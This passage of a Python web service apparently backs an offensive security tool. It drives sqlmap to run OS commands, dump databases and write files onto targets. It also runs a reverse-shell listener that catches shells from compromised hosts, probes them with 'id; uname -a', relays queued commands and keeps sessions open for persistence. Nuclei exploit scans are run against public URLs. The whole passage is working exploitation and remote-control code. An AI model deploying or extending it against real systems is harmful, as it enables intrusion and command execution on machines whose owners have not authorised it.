                            f"{proof or '(injection point confirmed; see raw sqlmap log for the payload block)'}"
                            f"\n\nReproduce:\n{repro_cmd}"
                        )[:4000],
                        "remediation": "Use parameterized queries / prepared statements; validate input; least-privilege DB accounts.",
                        "references": ["https://owasp.org/www-community/attacks/SQL_Injection"],
                    }
                )

            return {
                "ok": True,
                "tool": "sqlmap",
                "url": url,
                "elapsedMs": int((time.time() - started) * 1000),
                "findings": findings,
                "injectable": injectable,
                "dbms": dbms,
                "challengeWall": wall_vendor,
                "logTail": out[-3000:],
                # Legacy request field; it is NOT execution proof. Consumers
                # must use osCmdOutput for captured target command output.
                "osCmd": req.os_cmd,
                "osCmdOutput": os_cmd_output,
                "dumped": dump_rows is not None,
                "dumpTail": dump_rows,
                # SQLMap phrases a successful --file-write in several ways
                # depending on technique/size mismatch; any of these means the
                # destination file now exists server-side.
                "fileWritten": bool(req.file_write and req.file_dest and (
                    "saved to" in low_all
                    or "successfully written" in low_all
                    or "is larger" in low_all
                    or "is smaller" in low_all
                    or "looks the same" in low_all
                )),
                "fileDest": req.file_dest if (req.file_write and req.file_dest) else None,
                "sqlRows": _parse_sqlmap_query_rows(out) if req.sql_query else None,
            }
    except subprocess.TimeoutExpired:
        raise HTTPException(status_code=504, detail="SQLMap timed out.") from None
    except HTTPException:
        raise
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e)[:500]) from e


# ---------------------------------------------------------------------------
# Reverse-shell listener (armed exploits). The sidecar container sits on the
# Docker network with outbound access to targets; targets connect BACK to us on
# a chosen high port. Sessions + output are stored under a token so the app can
# poll for captured shells / command output.
# ---------------------------------------------------------------------------
_listener_sessions: dict[str, dict[str, Any]] = {}
_listeners_lock = threading.Lock()


def _handle_shell(conn: socket.socket, addr, token: str, port: int) -> None:
    """Read from an accepted reverse shell until it closes; record transcript."""
    transcript: list[str] = []
    opened = time.time()

    def emit(text: str) -> None:
        # Store live so the app can verify markers while the shell is open;
        # committing only on close made in-session verification impossible.
        transcript.append(text)
        with _listeners_lock:
            sess = _listener_sessions.setdefault(token, {})
            sess.setdefault("transcript", []).append(text)

    try:
        conn.settimeout(2)
        # Banner (e.g. bash prompt).
        try:
            banner = conn.recv(4096)
            if banner:
                emit(banner.decode("utf-8", "replace"))
        except socket.timeout:
            pass
        # Give the shell a moment to settle, then poke it for a prompt.
        conn.settimeout(5)
        deadline = time.time() + 10
        while time.time() < deadline:
            try:
                conn.sendall(b"echo VSCAPE-SESSION-UP; id; uname -a\n")
                data = conn.recv(8192)
                if data:
                    emit(data.decode("utf-8", "replace"))
                    if "VSCAPE-SESSION-UP" in transcript[-1]:
                        break
                else:
                    break
            except socket.timeout:
                continue
            except OSError:
                break
        # Keep reading whatever the shell emits until it closes (caller can
        # also send commands via /listener/{token}/send).
        conn.settimeout(5)
        idle = time.time()
        while time.time() - idle < 120:
            try:
                data = conn.recv(8192)
                if not data:
                    break
                emit(data.decode("utf-8", "replace"))
                idle = time.time()
            except socket.timeout:
                # Check for queued commands from the app.
                with _listeners_lock:
                    sess = _listener_sessions.get(token)
                    queue = (sess or {}).get("queue") or []
                if queue:
                    try:
                        conn.settimeout(10)
                        conn.sendall(queue.pop(0).encode("utf-8") + b"\n")
                        idle = time.time()
                        continue
                    except OSError:
                        break
                # Also allow the session to be closed from the app.
                with _listeners_lock:
                    sess = _listener_sessions.get(token)
                    if sess and sess.get("stop"):
                        break
            except OSError:
                break
    finally:
        try:
            conn.close()
        except OSError:
            pass
        with _listeners_lock:
            sess = _listener_sessions.setdefault(token, {})
            sess["connected"] = False
            sess["closedAt"] = time.time()
            sess["durationSec"] = round(time.time() - opened, 1)


def _run_listener(token: str, port: int, seconds: int) -> None:
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind(("0.0.0.0", port))
        srv.listen(4)
        srv.settimeout(0.5)
    except OSError as e:
        with _listeners_lock:
            _listener_sessions[token] = {"error": f"bind failed: {e}"}
        return
    deadline = time.time() + seconds
    try:
        while True:
            with _listeners_lock:
                sess = _listener_sessions.get(token)
                if sess and sess.get("stop"):
                    break
                # Keep-alive: while a shell is connected the listener stays
                # open past the deadline (extend it) so sessions survive the
                # initial window; /stop is the only closer.
                connected = bool(sess and sess.get("connected"))
            if not connected and time.time() > deadline:
                break
            try:
                conn, addr = srv.accept()
            except socket.timeout:
                continue
            except OSError:
                # A reset during accept must not end the listener; only an
                # explicit stop or the deadline may.
                with _listeners_lock:
                    sess = _listener_sessions.get(token)
                    if sess and sess.get("stop"):
                        break
                continue
            with _listeners_lock:
                sess = _listener_sessions.setdefault(token, {})
                sess.setdefault("connections", []).append(f"{addr[0]}:{addr[1]}")
                sess["connected"] = True
                sess.setdefault("queue", [])
                sess.setdefault("transcript", [])
            # Handle sessions in their own thread so multiple shells are kept.
            threading.Thread(
                target=_handle_shell, args=(conn, addr, token, port), daemon=True
            ).start()
    finally:
        try:
            srv.close()
        except OSError:
            pass
        with _listeners_lock:
            sess = _listener_sessions.setdefault(token, {})
            sess.setdefault("connections", [])
            sess.setdefault("transcript", [])
            # Signals that the port is released, so a forced replacement can bind.
            sess["ended"] = True


@app.post("/listener/start")
def start_listener(req: ListenerRequest) -> dict[str, Any]:
    if req.force:
        with _listeners_lock:
            for sess in _listener_sessions.values():
                if sess.get("port") == req.port:
                    sess["stop"] = True
        # The accept loop wakes on a sub-second timeout; wait until the port is
        # actually released before binding the replacement.
        deadline = time.time() + 6
        while time.time() < deadline:
            with _listeners_lock:
                busy = any(
                    s.get("port") == req.port and not s.get("ended")
                    for s in _listener_sessions.values()
                )
            if not busy:
                break
            time.sleep(0.1)
    else:
        with _listeners_lock:
            # A live session on the requested port is reused rather than
            # rejected: sequential persistence campaigns then share one port.
            for existing_token, sess in _listener_sessions.items():
                if sess.get("port") == req.port and sess.get("connected") and not sess.get("stop"):
                    return {"ok": True, "token": existing_token, "port": req.port, "seconds": req.seconds, "reused": True}
    with _listeners_lock:
        token = uuid.uuid4().hex[:12]
        _listener_sessions[token] = {"port": req.port, "seconds": req.seconds}
    threading.Thread(
        target=_run_listener, args=(token, req.port, req.seconds), daemon=True
    ).start()
    return {"ok": True, "token": token, "port": req.port, "seconds": req.seconds}


@app.get("/listener/{token}")
def get_listener(token: str) -> dict[str, Any]:
    with _listeners_lock:
        sess = _listener_sessions.get(token)
        if not sess:
            raise HTTPException(status_code=404, detail="Unknown listener token.")
        out = dict(sess)
        out["transcript"] = "".join(out.get("transcript") or [])[-8000:]
        return out


@app.get("/listener/{token}/history")
def get_listener_history(token: str) -> dict[str, Any]:
    """Full cumulative transcript (not truncated) for completed runs."""
    with _listeners_lock:
        sess = _listener_sessions.get(token)
        if not sess:
            raise HTTPException(status_code=404, detail="Unknown listener token.")
        out = dict(sess)
        out["transcript"] = "".join(out.get("transcript") or [])
        return out


@app.post("/listener/{token}/send")
def send_listener_cmd(token: str, body: dict[str, str]) -> dict[str, Any]:
    cmd = (body or {}).get("cmd", "").replace("\r", "").replace("\n", "").strip()
    if not cmd or len(cmd) > 500:
        raise HTTPException(status_code=400, detail="cmd required (max 500 chars).")
    with _listeners_lock:
        sess = _listener_sessions.get(token)
        if not sess:
            raise HTTPException(status_code=404, detail="Unknown listener token.")
        sess.setdefault("queue", []).append(cmd)
    return {"ok": True}


@app.post("/listener/{token}/stop")
def stop_listener(token: str) -> dict[str, Any]:
    with _listeners_lock:
        sess = _listener_sessions.get(token)
        if not sess:
            raise HTTPException(status_code=404, detail="Unknown listener token.")
        sess["stop"] = True
    return {"ok": True}


@app.post("/admin/update-templates")
def update_templates() -> dict[str, Any]:
    """Refresh the nuclei template catalog — the exploit coverage this sidecar
    provides. New/updated templates are how fresh exploit knowledge gets added
    to the tool automatically. Bounded: one run, 180s cap; failures are
    reported, never hidden. Token-protected by the service-auth middleware."""
    try:
        proc = subprocess.run(
            [NUCLEI_BIN, "-update-templates"],
            capture_output=True,
            text=True,
            timeout=180,
        )
    except subprocess.TimeoutExpired:
        raise HTTPException(status_code=504, detail="Template update timed out (180s).") from None
    except FileNotFoundError:
        raise HTTPException(status_code=500, detail="Nuclei binary not found.") from None
    output = ((proc.stdout or "") + (proc.stderr or "")).strip()
    return {
        "ok": proc.returncode == 0,
        "exitCode": proc.returncode,
        "output": output[-800:],
    }


# --------------------------------------------------------------------------
# Endpoints. Prefer the async start/poll pair (used by the app); the synchronous
# variants remain for manual diagnostics (curl) but can trip client timeouts.
# --------------------------------------------------------------------------


@app.post("/nuclei")
def run_nuclei(req: NucleiRequest) -> dict[str, Any]:
    assert_public_url(req.url.strip())
    if not _sem.acquire(blocking=False):
        raise HTTPException(status_code=429, detail="Scanner busy — try again shortly.")
    try:
        return _do_nuclei(req)
    finally:
        _sem.release()


@app.post("/sqlmap")
def run_sqlmap(req: SqlmapRequest) -> dict[str, Any]:
    assert_public_url(req.url.strip())
    if not _sem.acquire(blocking=False):
        raise HTTPException(status_code=429, detail="Scanner busy — try again shortly.")
    try:
        return _do_sqlmap(req)
    finally:
        _sem.release()


@app.post("/nuclei/start")
def start_nuclei(req: NucleiRequest) -> dict[str, Any]:
    # Validate the URL synchronously so a bad target fails fast with 400 instead
    # of surfacing later as a job error the caller has to poll for.
    assert_public_url(req.url.strip())
    return _start_job("nuclei", lambda _job_id: _do_nuclei(req))


@app.post("/sqlmap/start")
def start_sqlmap(req: SqlmapRequest) -> dict[str, Any]:
    assert_public_url(req.url.strip())
    return _start_job("sqlmap", lambda job_id: _do_sqlmap(req, job_id))


@app.delete("/job/{job_id}")
def cancel_sqlmap_job(job_id: str) -> dict[str, Any]:
    # State transition and live-process termination share the registry lock so
    # process registration cannot race a delete and leave an orphaned SQLMap.
    with _jobs_lock:
        job = _jobs.get(job_id)
        if not job:
            raise HTTPException(status_code=404, detail="Unknown or expired job id.")
        if job.get("tool") != "sqlmap":
            raise HTTPException(status_code=400, detail="Only SQLMap jobs can be cancelled.")
        status = job.get("status")
        if status in {"queued", "running"}:
            job["status"] = "cancelled"
            job["updated"] = time.time()
            proc = job.get("process")
            if isinstance(proc, subprocess.Popen):
                _terminate_sqlmap_process(proc)
            status = "cancelled"
        return {"ok": True, "status": status, "tool": "sqlmap"}


@app.get("/job/{job_id}")
def get_job(job_id: str) -> dict[str, Any]:
    with _jobs_lock:
        job = _jobs.get(job_id)
        if not job:
            raise HTTPException(status_code=404, detail="Unknown or expired job id.")
        status = job.get("status")
        out: dict[str, Any] = {"ok": True, "status": status, "tool": job.get("tool")}
        if status == "done":
            out["result"] = job.get("result")
        elif status == "error":
            out["detail"] = job.get("detail")
        return out
